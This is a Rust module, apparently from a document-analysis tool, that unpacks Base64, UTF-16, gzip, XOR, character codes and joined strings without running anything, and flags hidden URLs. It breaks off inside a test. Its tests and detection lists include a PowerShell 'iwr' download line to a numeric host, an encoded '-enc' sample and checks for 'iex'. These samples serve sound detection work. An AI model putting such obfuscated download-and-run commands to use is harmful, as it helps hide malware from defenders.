//! Unpacks text and data that a document keeps packed, layer by layer.
//!
//! A macro or a page seldom carries its command or its address in the open. They are kept
//! as Base64, as hex digits, as lists of character codes, in pieces that are joined when the
//! macro runs, compressed, or XORed with a one-byte key, and often several of these one
//! inside the other. Each of these is undone here as far as it can be done without running
//! anything. What comes out is searched like the rest of the document, and how it was
//! packed is reported.

use crate::document::{kind_of, DocumentFeatures};
use crate::{filters, fold, mime, script, shellcode};
use regex::Regex;
use serde::{Deserialize, Serialize};
use std::collections::BTreeSet;
use std::sync::OnceLock;

/// How many layers are undone one inside the other.
const DEEPEST: usize = 6;
/// The most unpacked texts that are reported for one file.
const MOST_RESULTS: usize = 40;
/// The most packed pieces of one file that are tried.
const MOST_TRIED: usize = 5_000;
/// The most unpacked bytes of one file together.
const LARGEST_TOTAL: usize = 32 << 20;
/// How many characters of an unpacked text are in the report.
const LONGEST_SHOWN: usize = 2_000;
/// How many bytes of something else may be before a text.
const MOST_BEFORE: usize = 12;
/// The text that is searched under a one-byte XOR key.
const UNDER_KEY: &[&[u8]] = &[b"http://", b"https://", b"powershell", b"kernel32"];

/// A text that was packed in the document.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct Decoded {
    /// How it was packed, from the outside in, for example `Base64 > UTF-16`.
    pub chain: String,
    /// The length of the whole text.
    pub size: u64,
    /// The SHA-256 of the whole text.
    pub sha256: String,
    /// The text, or its start if it is long.
    pub text: String,
    /// The whole text, if files are to be saved. It is not part of the report.
    #[serde(skip)]
    pub bytes: Vec<u8>,
}

/// What was done so far, to keep within the limits.
#[derive(Default)]
struct Work {
    tried: usize,
    bytes: usize,
    seen: BTreeSet<String>,
}

fn pattern(cell: &'static OnceLock<Regex>, text: &str) -> &'static Regex {
    cell.get_or_init(|| Regex::new(text).expect("a fixed pattern"))
}

fn addresses() -> &'static Regex {
    static FOUND: OnceLock<Regex> = OnceLock::new();
    pattern(&FOUND, r#"(?i)https?://[^\s"'<>\)\]]+"#)
}

/// The bytes as text, if they are text: nearly all printable, and with letters.
fn as_text(bytes: &[u8]) -> Option<String> {
    if bytes.len() < 8 || bytes.contains(&0) {
        return None;
    }
    let printable = bytes
        .iter()
        .filter(|byte| matches!(**byte, b'\t' | b'\r' | b'\n' | 0x20..=0x7e))
        .count();
    let letters = bytes
        .iter()
        .filter(|byte| byte.is_ascii_alphabetic())
        .count();
    (printable * 100 >= bytes.len() * 95 && letters >= 4)
        .then(|| String::from_utf8_lossy(bytes).into_owned())
}

/// The bytes as text of two bytes a character (UTF-16, low byte first), if they are that.
fn as_wide_text(bytes: &[u8]) -> Option<String> {
    let bytes = bytes.strip_prefix(&[0xff, 0xfe]).unwrap_or(bytes);
    if bytes.len() < 16 {
        return None;
    }
    let pairs = bytes.len() / 2;
    let plain = bytes
        .chunks_exact(2)
        .filter(|pair| pair[1] == 0 && matches!(pair[0], b'\t' | b'\r' | b'\n' | 0x20..=0x7e))
        .count();
    if plain * 100 < pairs * 95 {
        return None;
    }
    let units: Vec<u16> = bytes
        .chunks_exact(2)
        .map(|pair| u16::from_le_bytes([pair[0], pair[1]]))
        .collect();
    Some(String::from_utf16_lossy(&units))
}

/// Whether a text starts with letters, digits or the marks that text starts with, and not
/// with what is left of other data.
fn is_clean(text: &str) -> bool {
    text.chars()
        .take(3)
        .all(|character| character == '\t' || (' '..='~').contains(&character))
}

fn from_hex(digits: &str) -> Vec<u8> {
    digits
        .as_bytes()
        .chunks_exact(2)
        .filter_map(|pair| u8::from_str_radix(std::str::from_utf8(pair).ok()?, 16).ok())
        .collect()
}

/// How many steps of a chain pack something: a change of the character set and the joining
/// of pieces do not.
fn packing_steps(chain: &str) -> usize {
    chain
        .split(" > ")
        .filter(|step| {
            !matches!(
                *step,
                "UTF-16" | "joined text" | "resolved text" | "reversed text"
            )
        })
        .count()
}

/// Whether the address is the name of a format, as packed pictures and documents have them:
/// `http://www.w3.org/2000/svg` leads nowhere.
fn names_a_format(address: &str) -> bool {
    let host = address
        .split_once("://")
        .map_or(address, |(_, after)| after)
        .split(['/', '?', '#', ':'])
        .next()
        .unwrap_or("")
        .to_ascii_lowercase();
    [
        "www.w3.org",
        "w3.org",
        "ns.adobe.com",
        "purl.org",
        "schemas.openxmlformats.org",
        "schemas.microsoft.com",
        "xmlns.com",
        "ogp.me",
        "schema.org",
    ]
    .contains(&host.as_str())
}

/// Whether an address that a script joins from pieces is in the file for everyone to see.
/// Pages load the scripts of other sites with `(secure ? 'https://ssl' : 'http://www') +
/// '.site.example/a.js'` or `(secure ? 'https:' : 'http:') + '//site.example/a.js'`: the
/// address is cut at its scheme or after the first name of its host, and the rest stands in
/// one piece at the start of a text.
fn joined_in_plain_sight(original: &str, address: &str) -> bool {
    let Some((_, after)) = address.split_once("://") else {
        return false;
    };
    let quoted = |rest: &str| {
        ['\'', '"', '`']
            .iter()
            .any(|quote| original.contains(&format!("{quote}{rest}")))
    };
    if quoted(&format!("//{after}")) {
        return true;
    }
    // The rest of the host, from its first dot on, with what follows it
    let host_end = after.find(['/', '?', '#']).unwrap_or(after.len());
    match after[..host_end].find('.') {
        Some(dot) if after[dot..host_end].matches('.').count() >= 2 || host_end < after.len() => {
            quoted(&after[dot..])
        }
        _ => false,
    }
}

/// Notes a text that was unpacked, searches it, and unpacks what is packed inside it.
/// `original` is the text of the document as it was before anything was unpacked.
fn text_found(
    features: &mut DocumentFeatures,
    original: &str,
    text: String,
    chain: &str,
    depth: usize,
    work: &mut Work,
) {
    let trimmed = text.trim();
    if trimmed.len() < 8 || features.decoded.len() >= MOST_RESULTS {
        return;
    }
    let sha256 = crate::sha256_digest(text.as_bytes());
    if features.decoded.iter().any(|known| known.sha256 == sha256) {
        return;
    }
    let shown: String = trimmed.chars().take(160).collect();
    features.found(
        "packed_text",
        "Text is kept packed in the file and was unpacked",
        0,
        &format!("{chain}: {shown}"),
    );
    if packing_steps(chain) >= 2 {
        features.found(
            "layered_packing",
            "Text is packed in several layers, one inside the other",
            3,
            chain,
        );
    }
    for address in addresses().find_iter(&text).take(50) {
        let address = address.as_str();
        if !original.contains(address)
            && !features.text.contains(address)
            && !names_a_format(address)
            && !(packing_steps(chain) == 0 && joined_in_plain_sight(original, address))
        {
            features.found(
                "hidden_url",
                "An address is in the file only as packed text",
                2,
                &format!("{chain}: {address}"),
            );
        }
    }
    script::checks(features, &format!("unpacked text ({chain})"), &text);
    crate::obfuscation::unpacked_checks(features, &format!("unpacked text ({chain})"), &text);
    features.decoded.push(Decoded {
        chain: chain.to_string(),
        size: text.len() as u64,
        sha256,
        text: text.chars().take(LONGEST_SHOWN).collect(),
        bytes: match crate::document::KEEP_BYTES.load(std::sync::atomic::Ordering::Relaxed) {
            true => text.clone().into_bytes(),
            false => Vec::new(),
        },
    });
    features.text.push_str(&text);
    features.text.push('\n');
    unpack_text(features, original, &text, chain, depth, work, false);
}

fn step(chain: &str, next: &str) -> String {
    match chain.is_empty() {
        true => next.to_string(),
        false => format!("{chain} > {next}"),
    }
}

/// Looks at bytes that were unpacked: text, compressed data, a file, shellcode, or any of
/// these under a one-byte XOR key. `chain` says how the bytes were packed.
fn bytes_found(
    features: &mut DocumentFeatures,
    original: &str,
    bytes: &[u8],
    chain: &str,
    depth: usize,
    work: &mut Work,
) {
    if bytes.len() < 8 || depth > DEEPEST || work.bytes >= LARGEST_TOTAL {
        return;
    }
    work.bytes += bytes.len();
    // A program under a key is told by a long text. This is looked at first: under some keys
    // the bytes read as text, and under others their start unpacks as if it were compressed
    let program = shellcode::hidden_program(bytes);
    // And one under a key that is added, or under a key of several bytes
    let keyed = match program {
        Some(_) => None,
        None => shellcode::hidden_wide(bytes),
    };
    let is_hidden = program.is_some() || keyed.is_some();
    // Text of two bytes a character, also when a few bytes of something else are before it
    let wide = (0..=MOST_BEFORE.min(bytes.len() - 8))
        .find_map(|skipped| as_wide_text(&bytes[skipped..]).filter(|text| is_clean(text)));
    if let Some(text) = wide {
        return text_found(
            features,
            original,
            text,
            &step(chain, "UTF-16"),
            depth,
            work,
        );
    }
    if bytes.starts_with(&[0x1f, 0x8b, 8]) {
        if let Some(unpacked) = filters::gunzip(bytes, LARGEST_TOTAL) {
            return bytes_found(
                features,
                original,
                &unpacked,
                &step(chain, "gzip"),
                depth + 1,
                work,
            );
        }
    }
    let is_zlib = bytes[0] == 0x78 && (bytes[0] as u16 * 256 + bytes[1] as u16) % 31 == 0;
    if is_zlib {
        if let Some(unpacked) = filters::inflate(bytes, LARGEST_TOTAL, true) {
            return bytes_found(
                features,
                original,
                &unpacked,
                &step(chain, "zlib"),
                depth + 1,
                work,
            );
        }
    }
    if let Some(text) = as_text(bytes).filter(|_| !is_hidden) {
        return text_found(features, original, text, chain, depth, work);
    }
    let place = format!("unpacked data ({chain})");
    let sha256 = crate::sha256_digest(bytes);
    let known = features.embedded.iter().any(|file| file.sha256 == sha256);
    let kind = kind_of(bytes);
    if !matches!(kind, "unknown" | "picture" | "markup text" | "script") {
        if !known {
            features.found(
                "packed_file",
                "A file is kept packed in the text of the file",
                4,
                &format!("{chain} ({kind}, {} bytes)", bytes.len()),
            );
            features.embed(&place, bytes);
            if let Some(inner) = crate::ole::inside(bytes, 1) {
                features.absorb(inner, &place);
            }
        }
        return;
    }
    // Data that is compressed without a header, as the scripts of PowerShell pack it
    if bytes.len() >= 16 && !is_hidden {
        if let Some(unpacked) = filters::inflate(bytes, LARGEST_TOTAL, false) {
            let is_something = as_text(&unpacked).is_some()
                || as_wide_text(&unpacked).is_some()
                || kind_of(&unpacked) != "unknown";
            if is_something {
                return bytes_found(
                    features,
                    original,
                    &unpacked,
                    &step(chain, "deflate"),
                    depth + 1,
                    work,
                );
            }
        }
    }
    // Shellcode, as it is or under a key, and a program under a key
    let hits = shellcode::scan(bytes);
    let key = program
        .or_else(|| hits.iter().map(|hit| hit.key).find(|key| *key != 0))
        .or_else(|| {
            UNDER_KEY
                .iter()
                .filter_map(|needle| shellcode::under_key(bytes, needle))
                .map(|(_, key)| key)
                .find(|key| *key != 0)
        });
    if let Some(hidden) = keyed {
        let chain = step(chain, &hidden.how);
        if kind_of(&hidden.plain) != "unknown" {
            return bytes_found(features, original, &hidden.plain, &chain, depth + 1, work);
        }
        if !known {
            features.embed(&place, bytes);
        }
        return;
    }
    if let Some(key) = key {
        let plain = shellcode::xored(bytes, key);
        // A program that other bytes stand before is taken from its start
        let plain = match shellcode::from_program_start(&plain) {
            Some(program) => program.to_vec(),
            None => plain,
        };
        let chain = step(chain, &format!("XOR 0x{key:02x}"));
        if as_text(&plain).is_some() || kind_of(&plain) != "unknown" {
            return bytes_found(features, original, &plain, &chain, depth + 1, work);
        }
        if !known {
            // The data stays as it is, and what is readable in it is searched
            features.embed(&place, bytes);
            let readable = crate::keywords::readable_text(&plain, 6);
            if !readable.trim().is_empty() {
                features.found(
                    "packed_text",
                    "Text is kept packed in the file and was unpacked",
                    0,
                    &format!(
                        "{chain}: {}",
                        readable.lines().take(6).collect::<Vec<_>>().join(" | ")
                    ),
                );
                features.text.push_str(&readable);
            }
        }
    } else if !hits.is_empty() && !known {
        features.embed(&place, bytes);
        features
            .text
            .push_str(&crate::keywords::readable_text(bytes, 6));
    }
}

/// Whether bytes are text as they are.
pub fn is_text(bytes: &[u8]) -> bool {
    let printable = bytes
        .iter()
        .filter(|byte| matches!(**byte, b'\t' | b'\r' | b'\n' | 0x20..=0x7e))
        .count();
    printable * 100 >= bytes.len() * 95
}

/// Looks at bytes that a reader of a document format took out of the document. `how` says
/// where they were or how they were written, for example `hex digits in the text`.
pub fn bytes(features: &mut DocumentFeatures, bytes: &[u8], how: &str) {
    let mut work = Work::default();
    bytes_found(features, "", bytes, how, 1, &mut work);
}

/// Looks at text that a reader of a document format worked out from the document, for
/// example from the formulas of a sheet. `how` says from what.
pub fn worked_out(features: &mut DocumentFeatures, text: String, how: &str) {
    let mut work = Work::default();
    text_found(features, "", text, how, 1, &mut work);
}

/// A run of pieces of text that a script joins: text in quote marks and character codes.
struct Joined {
    pieces: Vec<String>,
    codes: usize,
}

/// Whether what stands between two pieces joins them: `&` or `+`, also over the end of a
/// line, or a new line that adds to the same name (`x = x & ...`).
fn joins(between: &str) -> bool {
    static PLAIN: OnceLock<Regex> = OnceLock::new();
    static ADDED: OnceLock<Regex> = OnceLock::new();
    if between.len() > 200 {
        return false;
    }
    let plain = pattern(&PLAIN, r"^[ \t)]*[&+][ \t(]*(?:_[ \t]*\r?\n[ \t]*)?$");
    if plain.is_match(between) {
        return true;
    }
    let added = pattern(
        &ADDED,
        r"^[ \t)]*;?[ \t]*\r?\n[ \t]*([A-Za-z_$][\w.$]*)[ \t]*(?:=[ \t]*([A-Za-z_$][\w.$]*)[ \t]*[&+]|\+=)[ \t(]*(?:_[ \t]*\r?\n[ \t]*)?$",
    );
    added
        .captures(between)
        .is_some_and(|found| match (found.get(1), found.get(2)) {
            (Some(name), Some(again)) => name.as_str().eq_ignore_ascii_case(again.as_str()),
            _ => true,
        })
}

/// The runs of joined pieces in a text.
fn joined(text: &str) -> Vec<Joined> {
    static PIECE: OnceLock<Regex> = OnceLock::new();
    let piece = pattern(
        &PIECE,
        r#"(?i)"((?:[^"\r\n]|"")*)"|'([^'\r\n]*)'|\bchrw?b?\$?[ \t]*\([ \t]*(?:&h([0-9a-f]{1,4})|(\d{1,5}))[ \t]*\)|\[char\][ \t]*\(?[ \t]*(?:0x([0-9a-f]{1,4})|(\d{1,5}))[ \t]*\)?"#,
    );
    let mut runs: Vec<Joined> = Vec::new();
    let mut current = Joined {
        pieces: Vec::new(),
        codes: 0,
    };
    let mut end = 0;
    for found in piece.captures_iter(text) {
        let whole = found.get(0).expect("the whole match");
        if !current.pieces.is_empty() && !joins(&text[end..whole.start()]) {
            runs.push(std::mem::replace(
                &mut current,
                Joined {
                    pieces: Vec::new(),
                    codes: 0,
                },
            ));
        }
        end = whole.end();
        let code = |hex: usize, decimal: usize| {
            found
                .get(hex)
                .and_then(|digits| u32::from_str_radix(digits.as_str(), 16).ok())
                .or_else(|| {
                    found
                        .get(decimal)
                        .and_then(|digits| digits.as_str().parse().ok())
                })
                .and_then(char::from_u32)
        };
        if let Some(quoted) = found.get(1) {
            current.pieces.push(quoted.as_str().replace("\"\"", "\""));
        } else if let Some(quoted) = found.get(2) {
            current.pieces.push(quoted.as_str().to_string());
        } else if let Some(character) = code(3, 4).or_else(|| code(5, 6)) {
            current.pieces.push(character.to_string());
            current.codes += 1;
        }
    }
    runs.push(current);
    runs.retain(|run| run.pieces.len() >= 2);
    runs
}

/// Whether joining the pieces shows something that no piece shows alone: an address, a
/// command, or text that is packed.
fn shows_more(original: &str, run: &Joined, whole: &str) -> bool {
    static PACKED: OnceLock<Regex> = OnceLock::new();
    if addresses()
        .find_iter(whole)
        .any(|address| !original.contains(address.as_str()))
    {
        return true;
    }
    if pattern(&PACKED, r"[A-Za-z0-9+/]{40,}").is_match(whole)
        && !run.pieces.iter().any(|piece| piece.len() >= 40)
    {
        return true;
    }
    let mut scratch = DocumentFeatures::default();
    script::checks(&mut scratch, "", whole);
    scratch
        .indicators
        .iter()
        .flat_map(|indicator| indicator.evidence.iter())
        .any(|evidence| {
            let word = evidence.trim_start_matches(": ").to_ascii_lowercase();
            !run.pieces
                .iter()
                .any(|piece| piece.to_ascii_lowercase().contains(&word))
        })
}

/// Whether a run of letters and digits is packed data and not a path or a long name: hex
/// digits, or as mixed as Base64 is.
fn is_packed(run: &str) -> bool {
    let has = |wanted: fn(&u8) -> bool| run.as_bytes().iter().any(wanted);
    let is_hex = run.bytes().all(|byte| byte.is_ascii_hexdigit());
    let slashes = run.bytes().filter(|byte| *byte == b'/').count();
    let different: BTreeSet<u8> = run.bytes().collect();
    is_hex && different.len() >= 6
        || has(u8::is_ascii_uppercase)
            && has(u8::is_ascii_lowercase)
            // Names in a path have a digit here and there, Base64 has them all over
            && run.bytes().filter(u8::is_ascii_digit).count() * 25 >= run.len()
            && different.len() >= 16
            && slashes * 16 <= run.len()
}

/// Works out the texts that a script builds from its constants, and looks at those that show
/// what the file does not show: an address on a host that is not named in it, a command, or
/// text that is packed.
fn constants(
    features: &mut DocumentFeatures,
    original: &str,
    text: &str,
    chain: &str,
    depth: usize,
    work: &mut Work,
) {
    static PACKED: OnceLock<Regex> = OnceLock::new();
    static HOST: OnceLock<Regex> = OnceLock::new();
    let packed = pattern(&PACKED, r"[A-Za-z0-9+/]{40,}");
    let host = pattern(&HOST, r#"(?i)https?://[^\s"'<>\)\]/?#]+"#);
    let results = fold::constants(text);
    if results.is_empty() {
        return;
    }
    let mut seen = original.to_ascii_lowercase();
    seen.push('\n');
    seen.push_str(&text.to_ascii_lowercase());
    seen.push('\n');
    seen.push_str(&features.text.to_ascii_lowercase());
    let is_new = |word: &str| !seen.contains(&word.to_ascii_lowercase());

    let mut telling: Vec<String> = Vec::new();
    let mut plain: Vec<String> = Vec::new();
    // The name of the command that runs a text, put together so that it is not in the script
    static RUNS: OnceLock<Regex> = OnceLock::new();
    let runs = pattern(&RUNS, r"(?i)\b(iex|invoke-expression)\b");
    let spelled = results.iter().find(|result| {
        let word = result.trim();
        word.eq_ignore_ascii_case("iex") || word.eq_ignore_ascii_case("invoke-expression")
    });
    if let (Some(word), false) = (spelled, runs.is_match(&seen)) {
        features.found(
            "script_obfuscation",
            "A script unpacks or puts together what it then runs",
            2,
            &format!(
                "{}: the name `{}`, which runs a text as a script, is put together from pieces",
                step(chain, "resolved text"),
                word.trim().to_ascii_lowercase()
            ),
        );
    }
    for result in results {
        if host.find_iter(&result).any(|found| is_new(found.as_str()))
            || packed
                .find_iter(&addresses().replace_all(&result, " "))
                .any(|found| is_packed(found.as_str()) && is_new(found.as_str()))
        {
            telling.push(result);
            continue;
        }
        let mut scratch = DocumentFeatures::default();
        script::checks(&mut scratch, "", &result);
        let shows_command = scratch
            .indicators
            .iter()
            .flat_map(|indicator| indicator.evidence.iter())
            .any(|evidence| is_new(evidence.trim_start_matches(": ")));
        if shows_command {
            telling.push(result);
        } else if addresses()
            .find_iter(&result)
            .any(|found| is_new(found.as_str()))
        {
            plain.push(result);
        }
    }
    // Text that is added to piece by piece gives every stage of it: only the last is kept
    let last = |results: Vec<String>| -> Vec<String> {
        let mut results = results;
        results.sort_by_key(|result| std::cmp::Reverse(result.len()));
        let mut kept: Vec<String> = Vec::new();
        for result in results {
            if kept.len() >= MOST_RESULTS {
                break;
            }
            if !kept.iter().any(|longer| longer.contains(result.trim())) {
                kept.push(result);
            }
        }
        kept
    };
    for result in last(telling) {
        if work.tried >= MOST_TRIED {
            break;
        }
        work.tried += 1;
        text_found(
            features,
            original,
            result,
            &step(chain, "resolved text"),
            depth + 1,
            work,
        );
    }
    // An address on a host that the file names anyway hides nothing. It is only listed
    for result in last(plain) {
        for address in addresses().find_iter(&result) {
            features.text.push_str(address.as_str());
            features.text.push('\n');
        }
    }
}

/// Unpacks what is packed in a text. `top` is true for the text of the document itself.
fn unpack_text(
    features: &mut DocumentFeatures,
    original: &str,
    text: &str,
    chain: &str,
    depth: usize,
    work: &mut Work,
    top: bool,
) {
    static PACKED: OnceLock<Regex> = OnceLock::new();
    static NUMBERS: OnceLock<Regex> = OnceLock::new();
    static ESCAPED: OnceLock<Regex> = OnceLock::new();
    static CODES: OnceLock<Regex> = OnceLock::new();
    static WORDS: OnceLock<Regex> = OnceLock::new();
    static BACKWARDS: OnceLock<Regex> = OnceLock::new();
    if depth >= DEEPEST {
        return;
    }

    // Scripts in the encoded form of the Windows Script Host
    if text.contains("#@~^") {
        for (script, fits) in script::decoded(text) {
            features.found(
                "encoded_script",
                "A script is in the encoded form of the Windows Script Host, which hides its text",
                3,
                match fits {
                    true => "decoded",
                    false => "decoded, and its checksum does not fit: it was changed after it was encoded",
                },
            );
            text_found(
                features,
                original,
                script,
                &step(chain, "encoded script"),
                depth + 1,
                work,
            );
        }
    }

    // Pieces that are joined, and character codes
    for run in joined(text) {
        if work.tried >= MOST_TRIED {
            break;
        }
        let whole: String = run.pieces.concat();
        if whole.trim().len() < 8 {
            continue;
        }
        let is_codes = run.codes >= 8 && run.codes * 2 >= run.pieces.len();
        if !is_codes && !shows_more(original, &run, &whole) {
            continue;
        }
        work.tried += 1;
        let how = match is_codes {
            true => "character codes",
            false => "joined text",
        };
        text_found(
            features,
            original,
            whole,
            &step(chain, how),
            depth + 1,
            work,
        );
    }

    // Addresses, in which long runs of letters and digits are usual
    let in_address: Vec<(usize, usize)> = match top {
        true => addresses()
            .find_iter(text)
            .map(|found| (found.start(), found.end()))
            .collect(),
        false => Vec::new(),
    };
    let within = |start: usize, end: usize| {
        let at = in_address.partition_point(|span| span.1 < end);
        in_address
            .get(at)
            .is_some_and(|span| span.0 <= start && end <= span.1)
    };

    // Base64 and hex digits, also over the ends of lines
    let packed = pattern(
        &PACKED,
        r"[A-Za-z0-9+/]{24,}(?:\r?\n[A-Za-z0-9+/]{4,})*={0,2}",
    );
    for found in packed.find_iter(text) {
        if work.tried >= MOST_TRIED || work.bytes >= LARGEST_TOTAL {
            break;
        }
        if within(found.start(), found.end()) {
            continue;
        }
        let whole = found.as_str();
        let first_line = whole.lines().next().unwrap_or(whole);
        for candidate in [whole, first_line] {
            let letters: String = candidate
                .chars()
                .filter(|c| !c.is_ascii_whitespace())
                .collect();
            if letters.bytes().all(|byte| byte.is_ascii_alphabetic())
                || letters.bytes().all(|byte| byte.is_ascii_digit())
                || !work.seen.insert(crate::sha256_digest(letters.as_bytes()))
            {
                continue;
            }
            work.tried += 1;
            let before = (features.decoded.len(), features.embedded.len());
            let is_hex =
                letters.len() % 2 == 0 && letters.bytes().all(|byte| byte.is_ascii_hexdigit());
            if is_hex && letters.len() >= 32 {
                bytes_found(
                    features,
                    original,
                    &from_hex(&letters),
                    &step(chain, "hex"),
                    depth + 1,
                    work,
                );
            } else if !is_hex {
                // Letters of something else can stand right before the packed text, as the
                // name of a control does in a form: the first letters are left out in turn
                for skipped in 0..4.min(letters.len() / 16) {
                    let unpacked = mime::base64(&letters.as_bytes()[skipped..]);
                    bytes_found(
                        features,
                        original,
                        &unpacked,
                        &step(chain, "Base64"),
                        depth + 1,
                        work,
                    );
                    if before != (features.decoded.len(), features.embedded.len()) {
                        break;
                    }
                }
            }
            if before != (features.decoded.len(), features.embedded.len())
                || candidate.len() == first_line.len()
            {
                break;
            }
        }
    }

    // Bytes that are written one by one: 0x41, 0x42 and \x41\x42 and %u4141
    let numbers = pattern(
        &NUMBERS,
        r"(?i)(?:0x[0-9a-f]{2}[ \t]*,[ \t\r\n]*){15,}0x[0-9a-f]{2}",
    );
    for found in numbers.find_iter(text).take(50) {
        let digits: String = found
            .as_str()
            .split(',')
            .filter_map(|number| number.trim().get(2..4))
            .collect();
        bytes_found(
            features,
            original,
            &from_hex(&digits),
            &step(chain, "byte values"),
            depth + 1,
            work,
        );
    }
    let escaped = pattern(
        &ESCAPED,
        r"(?i)(?:\\x[0-9a-f]{2}){16,}|(?:%u[0-9a-f]{4}){8,}",
    );
    for found in escaped.find_iter(text).take(50) {
        let written = found.as_str();
        let unpacked: Vec<u8> = match written.starts_with('%') {
            // Two bytes each, the low one first
            true => written
                .split("%u")
                .chain(written.split("%U"))
                .filter(|four| four.len() == 4)
                .flat_map(|four| {
                    let pair = from_hex(four);
                    [
                        pair.get(1).copied().unwrap_or(0),
                        pair.first().copied().unwrap_or(0),
                    ]
                })
                .collect(),
            false => from_hex(&written.replace("\\x", "").replace("\\X", "")),
        };
        bytes_found(
            features,
            original,
            &unpacked,
            &step(chain, "escaped bytes"),
            depth + 1,
            work,
        );
    }

    // The character codes that are handed to String.fromCharCode
    let codes = pattern(
        &CODES,
        r"(?i)fromcharcode[ \t]*\([ \t]*((?:\d{1,5}[ \t]*,[ \t\r\n]*){7,}\d{1,5})[ \t]*\)",
    );
    for found in codes.captures_iter(text).take(50) {
        let whole: String = found[1]
            .split(',')
            .filter_map(|number| number.trim().parse::<u32>().ok())
            .filter_map(char::from_u32)
            .collect();
        text_found(
            features,
            original,
            whole,
            &step(chain, "character codes"),
            depth + 1,
            work,
        );
    }
    // Lists of numbers that a command turns into characters: 72,101,108 ... | % { [char]$_ }
    let words = pattern(
        &WORDS,
        r"((?:\d{2,3}[ \t]*,[ \t]*){15,}\d{2,3})[^\r\n]{0,80}(?i:\[char\]|-as[ \t]+\[char)",
    );
    for found in words.captures_iter(text).take(50) {
        let whole: String = found[1]
            .split(',')
            .filter_map(|number| number.trim().parse::<u32>().ok())
            .filter_map(char::from_u32)
            .collect();
        text_found(
            features,
            original,
            whole,
            &step(chain, "character codes"),
            depth + 1,
            work,
        );
    }

    // An address that is written backwards
    let backwards = pattern(&BACKWARDS, r#"[^\s"'<>]{4,200}//:s?ptth"#);
    for found in backwards.find_iter(text).take(50) {
        let turned: String = found.as_str().chars().rev().collect();
        text_found(
            features,
            original,
            turned,
            &step(chain, "reversed text"),
            depth + 1,
            work,
        );
    }

    // What a script builds in other ways than those above. This is last, so that only what
    // they did not show is reported
    constants(features, original, text, chain, depth, work);
}

/// Unpacks what is packed in the text of a document, and adds what comes out to the text
/// in which URLs are searched.
pub fn layers(features: &mut DocumentFeatures) {
    let original = std::mem::take(&mut features.text);
    let mut work = Work::default();
    unpack_text(features, &original, &original, "", 0, &mut work, true);
    let unpacked = std::mem::replace(&mut features.text, original);
    features.text.push_str(&unpacked);
    if work.tried >= MOST_TRIED {
        features.analysis_notes.push(format!(
            "more than {MOST_TRIED} pieces of the file look packed: the rest was not unpacked"
        ));
    }
    if features.decoded.len() >= MOST_RESULTS {
        features.analysis_notes.push(format!(
            "more than {MOST_RESULTS} packed texts were unpacked: the rest is not reported"
        ));
    }
}

#[cfg(test)]
pub mod samples {
    //! Packed text for tests.

    pub fn base64(bytes: &[u8]) -> String {
        const LETTERS: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        let mut packed = String::new();
        for three in bytes.chunks(3) {
            let bits = (three[0] as u32) << 16
                | (*three.get(1).unwrap_or(&0) as u32) << 8
                | *three.get(2).unwrap_or(&0) as u32;
            for place in 0..4 {
                packed.push(match place <= three.len() {
                    true => LETTERS[(bits >> (18 - 6 * place) & 63) as usize] as char,
                    false => '=',
                });
            }
        }
        packed
    }

    pub fn wide(text: &str) -> Vec<u8> {
        text.encode_utf16()
            .flat_map(|unit| unit.to_le_bytes())
            .collect()
    }

    /// Bytes in a gzip file, stored without being made smaller.
    pub fn gzip(bytes: &[u8]) -> Vec<u8> {
        let mut packed = vec![0x1f, 0x8b, 8, 0, 0, 0, 0, 0, 0, 0xff];
        packed.push(1);
        packed.extend((bytes.len() as u16).to_le_bytes());
        packed.extend((!(bytes.len() as u16)).to_le_bytes());
        packed.extend(bytes);
        packed.extend([0u8; 8]);
        packed
    }
}

#[cfg(test)]
mod tests {
    use super::samples::{base64, gzip, wide};
    use super::*;

    fn unpacked(text: &str) -> DocumentFeatures {
        let mut features = DocumentFeatures {
            text: text.to_string(),
            ..DocumentFeatures::default()
        };
        layers(&mut features);
        features
    }

    fn ids(features: &DocumentFeatures) -> Vec<&str> {
        features
            .indicators
            .iter()
            .map(|indicator| indicator.id.as_str())
            .collect()
    }

    fn chains(features: &DocumentFeatures) -> Vec<&str> {
        features
            .decoded
            .iter()
            .map(|decoded| decoded.chain.as_str())
            .collect()
    }

    #[test]
    fn a_command_in_base64_of_two_byte_characters_is_unpacked() {
        let command = "Write-Output (iwr -useb http://198.51.100.7/a.txt)";
        let features = unpacked(&format!("x = \"{}\"\n", base64(&wide(command))));
        assert_eq!(chains(&features), ["Base64 > UTF-16"]);
        assert_eq!(features.decoded[0].text, command);
        assert_eq!(features.decoded[0].size, command.len() as u64);
        assert_eq!(
            ids(&features),
            ["packed_text", "hidden_url", "script_downloads"]
        );
        assert!(features.text.contains("http://198.51.100.7/a.txt"));
        // The text of the document is still there, before what was unpacked
        assert!(features.text.starts_with("x = \""));
    }

    #[test]
    fn packed_text_right_after_other_letters_is_unpacked() {
        // As in the stream of a form: the name of a control, then its text
        let command = "Write-Output 'kept in a form' # http://example.test/form";
        for name in ["CheckBox1", "Box1", "Tip", "ab", "x"] {
            let features = unpacked(&format!("{name}{}", base64(&wide(command))));
            assert_eq!(chains(&features), ["Base64 > UTF-16"], "{name}");
            assert!(features.text.contains("http://example.test/form"), "{name}");
        }
    }

    #[test]
    fn layers_inside_layers_are_unpacked() {
        let inner = "$note = 'the page is at https://example.test/deep/page'";
        let middle = format!(
            "$s = New-Object IO.MemoryStream(,[Convert]::FromBase64String('{}'))",
            base64(&gzip(inner.as_bytes()))
        );
        let features = unpacked(&format!("-enc {}", base64(&wide(&middle))));
        assert_eq!(
            chains(&features),
            ["Base64 > UTF-16", "Base64 > UTF-16 > Base64 > gzip"]
        );
        assert_eq!(features.decoded[1].text, inner);
        assert!(ids(&features).contains(&"layered_packing"));
        assert!(features.text.contains("https://example.test/deep/page"));
    }

    #[test]
    fn character_codes_and_joined_pieces_are_put_together() {
        let codes: Vec<String> = "see http://example.test/codes"
            .chars()
            .map(|character| format!("ChrW({})", character as u32))
            .collect();
        let source = format!(
            "Sub A()\r\n x = {}\r\n x = x & {}\r\nEnd Sub\r\n",
            codes[..10].join(" & "),
            codes[10..].join(" & ")
        );
        let features = unpacked(&source);
        assert_eq!(chains(&features), ["character codes"]);
        assert_eq!(features.decoded[0].text, "see http://example.test/codes");
        assert_eq!(ids(&features), ["packed_text", "hidden_url"]);

        let split = unpacked(
            "u = \"htt\" & \"p://exa\" + _\r\n  \"mple.test/split\" & Chr(47) & \"x\"\r\n",
        );
        assert_eq!(chains(&split), ["joined text"]);
